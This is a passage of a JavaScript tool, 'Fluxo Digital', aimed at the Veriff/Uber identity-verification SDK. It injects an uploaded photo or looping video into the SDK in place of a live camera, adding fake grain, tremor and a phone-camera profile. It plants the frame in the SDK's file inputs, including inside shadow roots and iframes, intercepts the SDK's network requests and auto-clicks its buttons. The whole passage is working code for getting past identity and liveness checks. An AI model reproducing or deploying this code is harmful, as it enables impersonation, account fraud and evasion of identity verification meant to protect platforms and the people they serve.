          for (let j = 0; j < termos.length; j++) {
            if (t.indexOf(termos[j]) === 0) return true;
          }
        }
      } catch (e) {}
      return false;
    };
    setInterval(() => {
      const carregando = detectarSdkCarregando();
      if (carregando && !sdkCarregando) {
        DiagnosticoPro.aviso('sdk', 'SDK passou a exibir indicador de carregamento', { etapa: FluxoEstado.etapa });
      }
      sdkCarregando = carregando;
      const ociosoRede = Rede.ultimaAtividade ? (Date.now() - Rede.ultimaAtividade) : 1e9;
      if (carregando && FluxoEstado.etapa !== 'concluido' && ociosoRede > 6000 && Date.now() - ultimoAvisoCarregando > 8000) {
        ultimoAvisoCarregando = Date.now();
        DiagnosticoPro.aviso('sdk', 'SDK parado em "carregando" — confira a etapa e o último retorno de rede', {
          etapa: FluxoEstado.etapa, detalhe: FluxoEstado.detalhe, semRespostaHaMs: Math.round(ociosoRede)
        });
      }
    }, 2000);

    /* ── vigia de pontos de espera: avisa quando o fluxo fica parado/aguardando ── */
    let ultimoAvisoEspera = 0;
    setInterval(() => {
      const etapa = FluxoEstado.etapa;
      if (etapa === 'concluido' || etapa === 'falha') return;
      const parado = Date.now() - FluxoEstado.marcado;
      const limiar = etapa === 'inicial' ? 30000 : 45000;
      if (parado > limiar && Date.now() - ultimoAvisoEspera > 15000) {
        ultimoAvisoEspera = Date.now();
        DiagnosticoPro.aviso('fluxo', 'fluxo parado na etapa "' + etapa + '" há ' + Math.round(parado / 1000) + 's — aguardando ação', {
          etapa: etapa, detalhe: FluxoEstado.detalhe, aguardandoHaMs: parado
        });
      }
    }, 10000);

    /* ── painel de diagnóstico (resumo + etapa + eventos recentes) ── */
    const elDiagResumo = q('[data-fd-diag-resumo]');
    const elDiagEtapa = q('[data-fd-etapa]');
    const elDiagRecentes = q('[data-fd-diag-recentes]');
    const atualizarDiagnostico = () => {
      if (elDiagResumo) {
        const r = DiagnosticoPro.resumo();
        elDiagResumo.textContent = r.total + ' eventos · ' + r.erros + ' erro(s)/crítico(s)';
      }
      if (elDiagEtapa) {
        const ocioso = Math.max(0, Math.round((Date.now() - FluxoEstado.marcado) / 1000));
        const ultRede = Rede.ultimaAtividade ? Math.max(0, Math.round((Date.now() - Rede.ultimaAtividade) / 1000)) : null;
        let txt = 'etapa: ' + FluxoEstado.etapa + (FluxoEstado.detalhe ? ' · ' + FluxoEstado.detalhe : '') + ' · há ' + ocioso + 's';
        const visiveis = Rede.registros.filter((r) => !r.silencioso);
        const ultReq = visiveis.length ? visiveis[visiveis.length - 1] : null;
        if (ultReq) txt += ' · última: ' + ultReq.metodo + ' ' + ultReq.url.replace(/^https?:\/\/[^/]+/, '').slice(0, 42) + ' → ' + ultReq.regra;
        if (ultRede != null) txt += ' · rede há ' + ultRede + 's';
        if (sdkCarregando) txt += ' · SDK carregando…';
        if (FluxoEstado.etapa !== 'concluido' && FluxoEstado.etapa !== 'falha' && (ultRede == null || ultRede > 8)) {
          txt += ' ⚠ sem resposta de rede — SDK pode estar preso';
        }
        if (elDiagEtapa.textContent !== txt) elDiagEtapa.textContent = txt;
      }
      if (elDiagRecentes) {
        const recentes = DiagnosticoPro.eventos.slice(-8).reverse();
        const linhas = recentes.map(function (e) {
          return '[' + e.nivel + '] ' + e.horario.slice(11, 19) + ' · ' + e.descricao;
        }).join('\n');
        if (elDiagRecentes.textContent !== linhas) elDiagRecentes.textContent = linhas;
      }
    };
    setInterval(atualizarDiagnostico, 1000);
    atualizarDiagnostico();

    /* ── log ao vivo (sempre visível, sem trocar de aba) ── */
    const elLive = q('[data-fd-live-log]');
    const renderLive = () => {
      if (!elLive) return;
      const visiveis = Rede.registros.filter((r) => !r.silencioso).slice(-5).reverse();
      const linhas = visiveis.map((r) => {
        const rota = r.url.replace(/^https?:\/\/[^/]+/, '').slice(0, 44);
        const st = r.status === 0 ? '·' : String(r.status);
        return r.metodo + ' ' + rota + ' → ' + r.regra + ' · ' + st + ' · ' + r.payload;
      });
      let texto = linhas.length ? linhas.join('\n') : 'Aguardando rede e fluxo…';
      const extras = [];
      if (Rede.silenciosos) extras.push(Rede.silenciosos + ' telemetrias');
      if (FluxoEstado.etapa && FluxoEstado.etapa !== 'inicial') extras.push('etapa: ' + FluxoEstado.etapa);
      if (sdkCarregando) extras.push('SDK carregando…');
      if (extras.length) texto += '\n' + extras.join(' · ');
      if (elLive.textContent !== texto) elLive.textContent = texto;
    };
    setInterval(renderLive, 800);
    renderLive();

    const status = (texto) => {
      const el = q('[data-fd-status]');
      if (el) el.textContent = texto;
    };

    /* estado visual dos botões no celular: carregando / concluído / erro */
    function estadoBotao(el, estado, rotulo) {
      if (!el) return;
      el.classList.remove('carregando', 'ok', 'erro');
      if (estado === 'carregando') el.classList.add('carregando');
      else if (estado === 'ok') el.classList.add('ok');
      else if (estado === 'erro') el.classList.add('erro');
      if (rotulo != null) el.textContent = rotulo;
    }

    /* ── zoom / enquadramento ── */
    const sliderZoom = q('[data-fd-zoom]');
    const zoomOut = q('[data-fd-zoom-out]');
    const panOut = q('[data-fd-pan]');
    const aplicarZoom = (v) => {
      motor.zoom = clamp(v, CONFIG.zoomMin, CONFIG.zoomMax);
      if (sliderZoom && Math.abs(parseFloat(sliderZoom.value) - motor.zoom) > 0.001) {
        sliderZoom.value = String(motor.zoom);
      }
      if (zoomOut) zoomOut.textContent = virgula(motor.zoom) + '×';
    };

    const js = new Joystick(q('[data-fd-js]'), q('[data-fd-knob]'), (nx, ny, deltaZoom) => {
      motor.panX = nx; motor.panY = ny;
      if (deltaZoom) aplicarZoom(motor.zoom + deltaZoom);
      if (panOut) panOut.textContent = virgula(nx) + ' · ' + virgula(ny);
    });

    /* ── mídia ── */
    async function usarArquivo(arquivo) {
      if (!arquivo) return;
      try {
        await motor.usarFonte(arquivo);
        const f = motor.fonte;
        FluxoEstado.marcar('midia', 'mídia pronta — aguardando confirmação · ' + f.nome + ' ' + f.largura + '×' + f.altura);
        log('🖼 [2/5] ' + (f.tipo === 'video' ? 'vídeo carregado' : 'foto carregada') + ' (aguardando confirmação): sensor ' + motor.sensor.width + '×' + motor.sensor.height +
            ' → saída ' + CONFIG.largura + '×' + CONFIG.altura);
        q('[data-fd-info]').textContent =
          f.nome + ' · ' + f.largura + '×' + f.altura +
          (f.tipo === 'video' ? ' · em loop contínuo' : '') +
          ' · sensor ' + motor.sensor.width + '×' + motor.sensor.height;
        const elTecnica = q('[data-fd-info-tecnica]');
        if (elTecnica) {
          const orientacao = f.altura > f.largura ? 'retrato' : (f.largura > f.altura ? 'paisagem' : 'quadrada');
          elTecnica.textContent = 'formato ' + (arquivo.type || 'desconhecido') + ' · ' + kilo(arquivo.size) +
            ' · ' + f.largura + '×' + f.altura + ' · ' + orientacao + ' · origem: arquivo local';
        }
        status('Mídia no ar. Enquadre no joystick e envie ao servidor.');
        aplicarZoom(1);
        js.centro();
        if (modoRemoto && CONFIG.remotoOcultarPainel) ocultarPainel();
        mostrarConfirmar();
        log('✅ mídia pronta — aguardando confirmação. Confirme no botão do SDK na tela do celular ou em "Enviar (celular)" no gerenciador do PC.');

        // Perfil automático estilo câmera frontal de celular (ex.: iPhone XS):
        // encaixa a saída num perfil de smartphone assim que a mídia entra
        // (imagem ou vídeo), mantendo a proporção consistente para o SDK.
        if (CONFIG.qualidadeAutomatica && (f.tipo === 'imagem' || f.tipo === 'video')) {
          const retrato = f.altura > f.largura;
          const alvo = retrato ? (CONFIG.perfilAutomatico || '1080x1920') : '1280x720';
          const par = String(alvo).split('x');
          aplicarResolucao(parseInt(par[0], 10), parseInt(par[1], 10));
        }

        // Envio automático: aguarda o quadro/reconexão estabilizar antes de
        // capturar, para não enviar frame vazio ou meio desenhado.
        if (CONFIG.envioAutomatico) {
          const atraso = CONFIG.envioAtrasoMs || 700;
          log('🚀 foto selecionada → auto-envio em ' + atraso + 'ms (aguardando o quadro estabilizar)…');
          setTimeout(function () {
            enviar(true).catch(function (er) { log('❌ auto-envio: ' + ((er && er.message) || er)); });
          }, atraso);
        }
      } catch (e) {
        status('Falha ao carregar a mídia: ' + e.message);
      }
    }

    q('[data-fd-arquivo]').addEventListener('change', (e) => {
      usarArquivo(e.target.files && e.target.files[0]);
    });

    const zona = q('[data-fd-zona]');
    zona.addEventListener('click', () => q('[data-fd-arquivo]').click());
    ['dragenter', 'dragover'].forEach((t) => zona.addEventListener(t, (e) => {
      e.preventDefault(); zona.classList.add('sobre');
    }));
    ['dragleave', 'drop'].forEach((t) => zona.addEventListener(t, (e) => {
      e.preventDefault(); zona.classList.remove('sobre');
    }));
    zona.addEventListener('drop', (e) => {
      const f = e.dataTransfer && e.dataTransfer.files && e.dataTransfer.files[0];
      if (f) usarArquivo(f);
    });
    doc.addEventListener('paste', (e) => {
      const itens = e.clipboardData && e.clipboardData.items;
      if (!itens) return;
      for (let i = 0; i < itens.length; i++) {
        if (itens[i].type && itens[i].type.indexOf('image') === 0) {
          const f = itens[i].getAsFile();
          if (f) { usarArquivo(f); e.preventDefault(); return; }
        }
      }
    });

    q('[data-fd-limpar]').addEventListener('click', () => {
      motor.montarFontePlaceholder();
      q('[data-fd-info]').textContent = 'nenhuma mídia escolhida';
      aplicarZoom(1); js.centro();
      status('Sensor de espera no ar.');
    });

    /* ── sliders ── */
    sliderZoom.addEventListener('input', (e) => aplicarZoom(parseFloat(e.target.value)));
    q('[data-fd-centralizar]').addEventListener('click', () => { js.centro(); aplicarZoom(1); motor.rotacao = 0; });
    q('[data-fd-zoom-in]').addEventListener('click', () => aplicarZoom(motor.zoom + 0.1));
    q('[data-fd-zoom-out]').addEventListener('click', () => aplicarZoom(motor.zoom - 0.1));
    q('[data-fd-girar]').addEventListener('click', () => {
      motor.rotacao = ((motor.rotacao || 0) + 90) % 360;
      log('🔄 foto girada para ' + motor.rotacao + '°.');
    });

    /* ── aparar (encaixar vs preencher) e restaurar ── */
    q('[data-fd-aparar]').addEventListener('click', () => {
      CONFIG.modoEncaixe = (CONFIG.modoEncaixe === 'preencher') ? 'ajustar' : 'preencher';
      log('🖼 enquadramento: ' + (CONFIG.modoEncaixe === 'preencher' ? 'preencher (aparar)' : 'ajustar (inteiro)') + '.');
    });
    q('[data-fd-restaurar]').addEventListener('click', () => {
      CONFIG.grain = PADRAO.grain;
      CONFIG.tremorMax = PADRAO.tremorMax;
      CONFIG.tremorMin = PADRAO.tremorMin;
      CONFIG.exposicaoMax = PADRAO.exposicaoMax;
      CONFIG.exposicaoMin = PADRAO.exposicaoMin;
      CONFIG.vinheta = PADRAO.vinheta;
      CONFIG.modoEncaixe = PADRAO.modoEncaixe;
      motor.zoom = 1; motor.panX = 0; motor.panY = 0; motor.rotacao = 0;
      motor.oscilador.minAmplitude = CONFIG.tremorMin;
      motor.oscilador.maxAmplitude = CONFIG.tremorMax;
      motor.montarTiles();
      const gs = q('[data-fd-grain]'); if (gs) gs.value = String(CONFIG.grain);
      const go = q('[data-fd-grain-out]'); if (go) go.textContent = String(CONFIG.grain);
      const ts = q('[data-fd-tremor]'); if (ts) ts.value = String(CONFIG.tremorMax);
      const to = q('[data-fd-tremor-out]'); if (to) to.textContent = CONFIG.tremorMax + 'px';
      const vt = q('[data-fd-vinheta]'); if (vt) vt.checked = !!CONFIG.vinheta;
      js.centro();
      aplicarZoom(1);
      log('↺ configuração restaurada.');
    });

    /* ── guia facial (composição visual) + FaceDetector quando disponível ── */
    const elGuia = q('[data-fd-guia-facial]');
    const elGuiaStatus = q('[data-fd-guia-status]');
    const chkGuia = q('[data-fd-guia]');
    let guiaAtivo = false;
    let detetorFaces = null;
    try { if (global.FaceDetector) detetorFaces = new global.FaceDetector({ fastMode: true, maxDetectedFaces: 1 }); } catch (e) { detetorFaces = null; }
    const aplicarGuia = () => { if (elGuia) elGuia.hidden = !guiaAtivo; };
    if (chkGuia) chkGuia.addEventListener('change', () => { guiaAtivo = chkGuia.checked; aplicarGuia(); if (!guiaAtivo && elGuiaStatus) elGuiaStatus.textContent = '—'; });
    aplicarGuia();
    const monitorarGuia = async () => {
      if (!guiaAtivo || !detetorFaces || !elGuiaStatus) return;
      const v = q('[data-fd-preview]');
      if (!v || !v.videoWidth) return;
      try {
        const faces = await detetorFaces.detect(v);
        if (!faces || !faces.length) { elGuiaStatus.textContent = 'nenhum rosto detectado'; return; }
        const f = faces[0].boundingBox;
        const cx = (f.x + f.width / 2) / v.videoWidth;
        const cy = (f.y + f.height / 2) / v.videoHeight;
        const fracao = f.width / v.videoWidth;
        let dica = 'centralizado';
        if (cx < 0.4 || cx > 0.6 || cy < 0.35 || cy > 0.55) dica = 'mover para o centro';
        if (fracao < 0.22) dica = 'aproximar o rosto';
        else if (fracao > 0.62) dica = 'afastar o rosto';
        elGuiaStatus.textContent = dica;
      } catch (e) { /* mantém o guia estático */ }
    };
    setInterval(monitorarGuia, 500);

    /* ── câmera nativa (getUserMedia real, sem simulação) ── */
    let streamCamera = null;
    const camVideo = q('[data-fd-camera-video]');
    const camInfo = q('[data-fd-camera-info]');
    const camSel = q('[data-fd-camera-dispositivo]');
    const encerrarCamera = () => {
      if (streamCamera) { try { streamCamera.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {} streamCamera = null; }
      if (camVideo) { try { camVideo.srcObject = null; } catch (e) {} }
      if (camInfo) camInfo.textContent = 'câmera inativa';
      log('📷 câmera encerrada.');
    };
    const listarCameras = async () => {
      const md = global.navigator && global.navigator.mediaDevices;
      if (!md || !md.enumerateDevices || !camSel) return;
      try {
        const lista = await md.enumerateDevices();
        const cams = lista.filter(function (d) { return d.kind === 'videoinput'; });
        camSel.innerHTML = '';
        cams.forEach(function (d, i) {
          const op = doc.createElement('option');
          op.value = d.deviceId;
          op.textContent = d.label || ('Câmera ' + (i + 1));
          camSel.appendChild(op);
        });
      } catch (e) { DiagnosticoPro.aviso('camera', 'falha ao listar câmeras', { mensagem: e.message }); }
    };
    q('[data-fd-camera-iniciar]').addEventListener('click', async () => {
      const md = global.navigator && global.navigator.mediaDevices;
      if (!md || !md.getUserMedia) { status('Câmera indisponível neste navegador.'); return; }
      encerrarCamera();
      const deviceId = camSel ? camSel.value : undefined;
      const constraints = { video: deviceId ? { deviceId: { exact: deviceId } } : true, audio: false };
      try {
        streamCamera = await md.getUserMedia(constraints);
        if (camVideo) { camVideo.srcObject = streamCamera; await camVideo.play().catch(function () {}); }
        const trilha = streamCamera.getVideoTracks()[0];
        const s = (trilha && trilha.getSettings) ? trilha.getSettings() : {};
        if (camInfo) camInfo.textContent = 'câmera ativa · ' + (s.width || '?') + '×' + (s.height || '?') + (trilha && trilha.label ? ' · ' + trilha.label : '');
        log('📷 câmera nativa ativada (' + ((trilha && trilha.label) || 'câmera') + ').');
      } catch (e) {
        DiagnosticoPro.erro('camera', 'falha ao ativar a câmera', { mensagem: e.message });
        status('Falha ao ativar a câmera: ' + e.message);
      }
    });
    q('[data-fd-camera-parar]').addEventListener('click', encerrarCamera);
    listarCameras();

    const grainSlider = q('[data-fd-grain]');
    const grainOut = q('[data-fd-grain-out]');
    grainSlider.addEventListener('input', (e) => {
      CONFIG.grain = parseInt(e.target.value, 10);
      grainOut.textContent = String(CONFIG.grain);
    });
    grainSlider.addEventListener('change', () => { motor.montarTiles(); });

    const tremorSlider = q('[data-fd-tremor]');
    const tremorOut = q('[data-fd-tremor-out]');
    tremorSlider.addEventListener('input', (e) => {
      const v = parseInt(e.target.value, 10);
      CONFIG.tremorMax = v;
      CONFIG.tremorMin = Math.min(PADRAO.tremorMin, v);
      motor.oscilador.maxAmplitude = v;
      motor.oscilador.minAmplitude = CONFIG.tremorMin;
      tremorOut.textContent = v + 'px';
    });

    const expSlider = q('[data-fd-exp]');
    const expOut = q('[data-fd-exp-out]');
    expSlider.addEventListener('input', (e) => {
      const milli = parseInt(e.target.value, 10) * 10;
      CONFIG.exposicaoMax = milli / 1000;
      CONFIG.exposicaoMin = Math.min(CONFIG.exposicaoMin, CONFIG.exposicaoMax);
      expOut.textContent = virgula(CONFIG.exposicaoMax);
    });

    const fpsSlider = q('[data-fd-fps]');
    const fpsOut = q('[data-fd-fps-out]');
    fpsSlider.addEventListener('change', (e) => {
      CONFIG.fps = parseInt(e.target.value, 10);
      fpsOut.textContent = String(CONFIG.fps);
      Stream.reconectar();
      Stream.anexar(q('[data-fd-preview]'));
      if (Injetor.ultimoAlvo) Stream.anexar(Injetor.ultimoAlvo);
      log('Fluxo Digital · stream reaberto a ' + CONFIG.fps + ' fps (srcObject direto, sem RTCPeerConnection).');
    });

    function aplicarResolucao(largura, altura) {
      CONFIG.largura = largura;
      CONFIG.altura = altura;
      motor.redimensionar(largura, altura);
      Stream.reconectar();
      Stream.anexar(q('[data-fd-preview]'));
      if (Injetor.ultimoAlvo) Stream.anexar(Injetor.ultimoAlvo);
      const sel = q('[data-fd-res]');
      if (sel) sel.value = largura + 'x' + altura;
      log('📱 saída ajustada para ' + largura + '×' + altura + '.');
    }

    q('[data-fd-res]').addEventListener('change', (e) => {
      const par = e.target.value.split('x');
      aplicarResolucao(parseInt(par[0], 10), parseInt(par[1], 10));
    });

    q('[data-fd-vinheta]').addEventListener('change', (e) => {
      CONFIG.vinheta = e.target.checked ? PADRAO.vinheta : 0;
      motor.vinheta = null;
    });
    q('[data-fd-auto]').addEventListener('change', (e) => {
      CONFIG.autoResgate = e.target.checked;
      Injetor.autoResgate = e.target.checked;
    });
    q('[data-fd-modo]').addEventListener('change', (e) => {
      CONFIG.redeModo = e.target.value;
      log('Fluxo Digital · rede em modo "' + CONFIG.redeModo + '".');
    });

    /* ── captura / envio ── */
    let ultimoBlob = null;
    const capturar = async () => { ultimoBlob = await motor.quadro(CONFIG.jpegQualidade); return ultimoBlob; };

    const nomeArquivo = () => {
      const d = new Date();
      const p = (n) => String(n).padStart(2, '0');
      return 'FD_' + d.getFullYear() + p(d.getMonth() + 1) + p(d.getDate()) + '_' +
             p(d.getHours()) + p(d.getMinutes()) + p(d.getSeconds()) + '.jpg';
    };

    function raizesComSombra(raiz) {
      const raizes = [];
      const vistos = new Set();
      const visitar = (root) => {
        if (!root || vistos.has(root)) return;
        vistos.add(root);
        raizes.push(root);
        try {
          const todos = root.querySelectorAll('*');
          for (let i = 0; i < todos.length; i++) {
            const sr = todos[i].shadowRoot;
            if (sr) visitar(sr);
          }
          const iframes = root.querySelectorAll('iframe');
          for (let i = 0; i < iframes.length; i++) {
            let fdoc = null;
            try { fdoc = iframes[i].contentDocument; } catch (e) { fdoc = null; }
            if (fdoc) visitar(fdoc);
          }
        } catch (e) {}
      };
      visitar(raiz);
      return raizes;
    }

    function acionarGatilho() {
      const raizes = raizesComSombra(doc);
      for (let r = 0; r < raizes.length; r++) {
        const botoes = raizes[r].querySelectorAll('button,[role=button],a');
        for (let i = 0; i < botoes.length; i++) {
          const b = botoes[i];
          if (b.closest('[data-fd-own]')) continue;
          if (b.disabled || b.getAttribute('aria-disabled') === 'true') continue;
          if (b.getAttribute('aria-hidden') === 'true') continue;
          const t = (b.textContent || '').trim().toLowerCase();
          if (!t || t.length > 28) continue;
          for (let j = 0; j < CONFIG.gatilhos.length; j++) {
            if (t.indexOf(CONFIG.gatilhos[j]) >= 0) {
              const rct = b.getBoundingClientRect();
              if (rct.width && rct.height) {
                if (r > 0) log('🔎 botão do SDK acionado dentro de shadow root.');
                b.click();
                return (b.textContent || '').trim();
              }
            }
          }
        }
      }
      return null;
    }

    /**
     * Escolhe o input[type=file] do SDK para receber o quadro.
     * Ordem de preferência: visível + habitável > habitável > qualquer um fora
     * do painel. Fica em cache por requisição porque o SDK recria o input a
     * cada passo do fluxo — chamar de novo a cada envio evita o input velho.
     */
    function escolherInputSDK() {
      let habitavel = null, qualquer = null;
      const raizes = raizesComSombra(doc);
      for (let r = 0; r < raizes.length; r++) {
        const candidatos = raizes[r].querySelectorAll('input[type=file]');
        for (let i = 0; i < candidatos.length; i++) {
          const el = candidatos[i];
          if (el.closest && el.closest('[data-fd-own]')) continue;        /* é o nosso painel */
          if (el.hasAttribute('webkitdirectory')) continue;               /* aceita pasta, não quadro */
          const visivel = !!(el.offsetWidth || el.offsetHeight || el.getClientRects().length);
          if (!qualquer) qualquer = el;
          if (el.disabled || el.getAttribute('aria-disabled') === 'true') continue;
          if (visivel) {
            if (r > 0) log('🔎 input do SDK encontrado dentro de shadow root.');
            return el;
          }
          if (!habitavel) habitavel = el;
        }
      }
      return habitavel || qualquer;
    }

    function aguardarPlayerSDK(limiteMs) {
      return new Promise(function (resolver) {
        const inicio = Date.now();
        const t = setInterval(function () {
          Injetor.varrer(false);
          const v = Injetor.ultimoAlvo;
          const pronto = v && v.isConnected && (v.videoWidth > 0 || v.readyState >= 1 || v.srcObject === Stream.stream);
          if (pronto || Date.now() - inicio > limiteMs) {
            clearInterval(t);
            resolver(pronto ? v : null);
          }
        }, 120);
      });
    }

    async function enviar(semAvancar) {
      /* modo observação: não injeta nada — a captura é feita com a câmera real */
      if (CONFIG.modoObservacao) {
        log('👁 [observação] envio do script ignorado — capture manualmente com a câmera do aparelho.');
        status('Modo observação: envio automático desativado.');
        return null;
      }
      /* injeta a mídia no SDK só agora (não antes da confirmação) */
      aguardandoMidia = false;
      const tipo = (motor.fonte && motor.fonte.tipo) || 'imagem';
      /* aguarda o <video>/player do SDK existir e estar pronto antes de capturar/injetar */
      const player = await aguardarPlayerSDK(6000);

      if (tipo === 'video') {
        /* fluxo de VÍDEO: só o stream contínuo (captureStream) — não captura quadro
           estático na mesma confirmação (evita conflito stream × frame). */
        if (!player) log('⚠ SDK ainda sem <video> para o stream — o injetor anexa assim que ele aparecer.');
        Injetor.varrer(true);
        FluxoEstado.marcar('enviando', 'stream de vídeo contínuo (captureStream, sem quadro estático)');
        status('Stream de vídeo no ar — o SDK lê o captureStream contínuo.');
        log('🎬 [vídeo] stream contínuo no ar (captureStream) — sem injeção de quadro estático.');
        if (semAvancar !== true) {
          const botao = acionarGatilho();
          if (botao) log('Fluxo Digital · gatilho do SDK acionado: "' + botao + '".');
          else log('⚠ nenhum botão de avançar achado — o SDK pode estar preso na câmera (aguardando stream).');
        }
        return null;
      }

      status('Capturando o quadro do Fluxo Digital…');
      const blob = await capturar();
      const nome = nomeArquivo();
      log('🔍 [3/5] quadro validado: ' + nome + ' · ' + kilo(blob.size) + (blob && blob.size ? '' : ' · ATENÇÃO: vazio!'));
      FluxoEstado.marcar('quadro', nome + ' · ' + kilo(blob.size));
      let arquivo = blob;
      try { arquivo = new File([blob], nome, { type: 'image/jpeg', lastModified: Date.now() }); } catch (e) {}

      /* 1) injeta SÓ no input do SDK — nunca no input do nosso painel.
         O primeiro input[type=file] fora do painel pode ser um input morto do
         SDK (disabled, escondido, webkitdirectory, dentro de label sem
         listeners): injetar nele é atirar o arquivo no vazio e o Veriff fica
         esperando uma change que nunca chega. Escolhe-se o que está de fato
         visível e habitável; sem nenhum visível, cai no primeiro que aceita
         arquivo e não está desabilitado. */
      const input = escolherInputSDK();
      if (input) {
        try {
          const dt = new DataTransfer();
          dt.items.add(arquivo);
          input.files = dt.files;
          /* 'input' antes de 'change': parte dos SDKs (React controlado) só
             escuta o input; os dois eventos saem borbulhando para cobrir os
             dois estilos de listener. */
          input.dispatchEvent(new Event('input', { bubbles: true }));
          input.dispatchEvent(new Event('change', { bubbles: true }));
          status('Quadro injetado no input do SDK · ' + nome + ' · ' + kilo(blob.size));
          log('📤 [4/5] quadro injetado no input do SDK · ' + nome + ' · ' + kilo(blob.size));
        } catch (e) {
          status('Input do SDK indisponível; seguindo pela rede. (' + e.message + ')');
          log('⚠ [4/5] input do SDK indisponível — seguindo só pela rede. (' + e.message + ')');
        }
      } else {
        const raizes = raizesComSombra(doc);
        let nInputs = 0, nIframes = 0;
        for (let r = 0; r < raizes.length; r++) {
          try { if (raizes[r].querySelectorAll) nInputs += raizes[r].querySelectorAll('input[type=file]').length; } catch (e) {}
        }
        try { nIframes = doc.querySelectorAll('iframe').length; } catch (e) {}
        status('Nenhum input do SDK à vista; enviando só pela rede. (' + kilo(blob.size) + ')');
        log('⚠ [4/5] nenhum input do SDK à vista (varri ' + raizes.length + ' raízes · ' + nInputs + ' input[type=file] · ' + nIframes + ' iframes) — enviando só pela rede. (' + kilo(blob.size) + ')');
      }

      /* 2) sobe pela rede interceptada */
      FluxoEstado.marcar('enviando', 'POST ' + CONFIG.endpointEnvio);
      try {
        const resp = await fetch(CONFIG.endpointEnvio, { method: 'POST', body: arquivo });
        const dados = await resp.json();
        const d = (dados && dados.data) ? dados.data : dados;
        const resumo = d ? JSON.stringify(d).slice(0, 110) : 'ok';
        const local = !!(resp && resp.fdInterceptada);
        status((local ? 'LOCAL (interceptada) ' : 'REDE ') + 'respondeu: ' + resumo + ' · ' + kilo(blob.size));
        log('✅ [5/5] ' + (local ? 'LOCAL (interceptada, sem rede externa)' : 'REDE (resposta real)') + ': POST ' + CONFIG.endpointEnvio + ' → 200 · ' + resumo + ' · ' + kilo(blob.size));
        FluxoEstado.marcar('concluido', resumo);
      } catch (e) {
        status('Envio falhou: ' + e.message);
        log('❌ [5/5] envio falhou: ' + e.message);
        FluxoEstado.marcar('falha', e.message);
      }

      /* 3) empurra o botão de avançar do SDK (desligue com FD.enviar(true)) */
      if (semAvancar !== true) {
        const botao = acionarGatilho();
        if (botao) log('Fluxo Digital · gatilho do SDK acionado: "' + botao + '".');
        else log('⚠ nenhum botão de avançar achado — o SDK pode estar preso na câmera (aguardando stream).');
      }
      return blob;
    }

    q('[data-fd-enviar]').addEventListener('click', () => {
      const btn = q('[data-fd-enviar]');
      estadoBotao(btn, 'carregando', 'Enviando…');
      const concluir = (ok) => {
        estadoBotao(btn, ok ? 'ok' : 'erro', ok ? '✓ Concluído' : '✗ Erro');
        setTimeout(() => estadoBotao(btn, null, 'Enviar'), 2600);
      };
      enviar().then(() => concluir(FluxoEstado.etapa !== 'falha')).catch(() => concluir(false));
    });
    q('[data-fd-enviar-live]').addEventListener('click', enviar);
    q('[data-fd-recapturar]').addEventListener('click', async () => {
      await capturar();
      status('Quadro recapturado · ' + kilo(ultimoBlob && ultimoBlob.size) + '.');
    });
    q('[data-fd-gatilho]').addEventListener('click', () => {
      const b = acionarGatilho();
      status(b ? 'Gatilho do SDK acionado: ' + b : 'Nenhum botão de avançar visível.');
    });
    q('[data-fd-reiniciar]').addEventListener('click', () => {
      Injetor.parar();
      Injetor.iniciar();
      Stream.reconectar();
      Stream.anexar(q('[data-fd-preview]'));
      if (Injetor.ultimoAlvo) Stream.anexar(Injetor.ultimoAlvo);
      log('Fluxo Digital · fluxo reiniciado.');
    });

    /* ── resumo completo + cópia para a área de transferência ── */
    const resumoCompleto = () => {
      const L = [];
      L.push('Fluxo Digital v' + FD_VERSION + ' — resumo completo');
      L.push('Gerado: ' + new Date().toISOString());
      L.push('User-Agent: ' + ((global.navigator && global.navigator.userAgent) || '—'));
      L.push('');
      L.push('── REDE (' + Rede.registros.length + ' registros) ──');
      if (!Rede.registros.length) L.push('(nenhuma requisição)');
      for (let i = 0; i < Rede.registros.length; i++) {
        const r = Rede.registros[i];
        const d = new Date(r.em);
        const h = String(d.getHours()).padStart(2, '0') + ':' + String(d.getMinutes()).padStart(2, '0') + ':' + String(d.getSeconds()).padStart(2, '0');
        L.push(h + ' ' + r.tipo + ' ' + r.metodo + ' ' + r.url + ' → ' + r.regra + (r.status != null ? ' · ' + r.status : '') + (r.payload ? ' · ' + r.payload : ''));
      }
      L.push('');
      L.push('── ESTADO DO FLUXO ──');
      L.push('etapa: ' + FluxoEstado.etapa + (FluxoEstado.detalhe ? ' · ' + FluxoEstado.detalhe : ''));
      L.push('interceptadas: ' + Rede.interceptados + ' · passagens: ' + Rede.passagens + ' · telemetrias: ' + Rede.silenciosos);
      L.push('mídia: ' + (motor.fonte ? motor.fonte.nome + ' ' + motor.fonte.largura + '×' + motor.fonte.altura : 'nenhuma'));
      L.push('');
      L.push('── LOG DO PAINEL (' + historicoLog.length + ' linhas) ──');
      for (let i = 0; i < historicoLog.length; i++) L.push(historicoLog[i]);
      L.push('');
      L.push('── EVENTOS (DiagnosticoPro) ──');
      L.push(DiagnosticoPro.exportar('txt'));
      return L.join('\n');
    };
    const copiarResumo = () => {
      const texto = resumoCompleto();
      if (global.navigator && global.navigator.clipboard && global.navigator.clipboard.writeText) {
        global.navigator.clipboard.writeText(texto)
          .then(function () { status('Logs copiados (' + texto.split('\n').length + ' linhas).'); })
          .catch(function () { status('Falha ao copiar.'); });
      } else {
        status('Área de transferência indisponível.');
      }
    };

    /* ── exportação de logs (DiagnosticoPro) ── */
    const baixarArquivo = (nome, conteudo, mime) => {
      try {
        const blob = new Blob([conteudo], { type: mime || 'application/octet-stream' });
        const url = global.URL.createObjectURL(blob);
        const a = doc.createElement('a');
        a.href = url; a.download = nome;
        doc.body.appendChild(a);
        a.click();
        setTimeout(function () { try { doc.body.removeChild(a); } catch (_) {} }, 100);
      } catch (e) {
        log('❌ falha ao exportar: ' + e.message);
      }
    };
    q('[data-fd-exportar-json]').addEventListener('click', () => baixarArquivo('fluxo-digital-diagnostico.json', DiagnosticoPro.exportar('json'), 'application/json'));
    q('[data-fd-exportar-txt]').addEventListener('click', () => baixarArquivo('fluxo-digital-diagnostico.txt', DiagnosticoPro.exportar('txt'), 'text/plain'));
    q('[data-fd-copiar]').addEventListener('click', copiarResumo);
    q('[data-fd-copiar-live]').addEventListener('click', copiarResumo);
    q('[data-fd-limpar-log]').addEventListener('click', () => {
      DiagnosticoPro.limpar();
      filaLog.length = 0;
      historicoLog.length = 0;
      const caixa = q('[data-fd-log]');
      if (caixa) caixa.textContent = '';
      status('Logs limpos.');
    });

    /* ── leitor da tela do SDK (lê o que a Veriff/Uber está exibindo) ── */
    let leitorTelaTimer = null;
    const leitorTela = {
      ativo: false,
